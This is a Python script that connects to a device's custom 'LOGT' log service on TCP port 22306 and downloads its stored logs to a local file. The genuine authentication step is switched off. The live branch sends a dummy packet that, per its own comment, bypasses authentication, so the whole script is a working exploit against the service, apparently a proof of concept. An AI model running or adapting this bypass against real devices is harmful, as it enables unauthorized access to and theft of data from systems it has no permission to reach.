#!/usr/bin/env python3

import socket
import struct
import sys


def pack_header(type: int, payload: bytes = b"") -> bytes:
    return struct.pack("<4sIII", b"LOGT", type, 0, len(payload)) + payload


def unpack_header(data: bytes) -> tuple[bytes, int, int, bytes]:
    assert len(data) >= 16
    magic, type, _, length = struct.unpack("<4sIII", data[:16])
    return (magic, type, length, data[16:])


def main():
    if len(sys.argv) != 2:
        print(f"USAGE: {sys.argv[0]} IP_ADDRESS", file=sys.stderr)
        exit(-1)

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((sys.argv[1], 22306))

    if False:
        # Proper authentication flow
        
        link_key = b"F" * 0x10

        auth_pkt = pack_header(0x48, link_key)
        sock.send(auth_pkt)

        print("Authenticating...")

        result_pkt = sock.recv(18)
        print(result_pkt)
        magic, type, length, data = unpack_header(result_pkt)
        # Valid authentication packet
        assert magic == b"LOGT"
        assert type == 0x49
        assert length == 2
        assert data == b"00"
    else:
        # Send dummy packet to bypass authentication
        sock.send(pack_header(0xFF))

    print("Requesting logs...")

    download_pkt = pack_header(0x46)
    sock.send(download_pkt)

    first_packet = sock.recv(28)
    magic, type, length, data = unpack_header(first_packet)
    # Valid first packet
    assert magic == b"LOGT"
    assert type == 0x47

    _, _, buffer_length = struct.unpack("<III", data)
    print(f"Have to download {buffer_length} bytes of data")

    with open("log-roll.bin", "wb") as log_file:
        received_data = 0
        while received_data < buffer_length:
            log_data = sock.recv(buffer_length - received_data)
            received_data += len(log_data)
            log_file.write(log_data)
            print(
                f"Downloaded {len(log_data)} bytes (total: {received_data}/{buffer_length})"
            )

    sock.close()


if __name__ == "__main__":
    main()
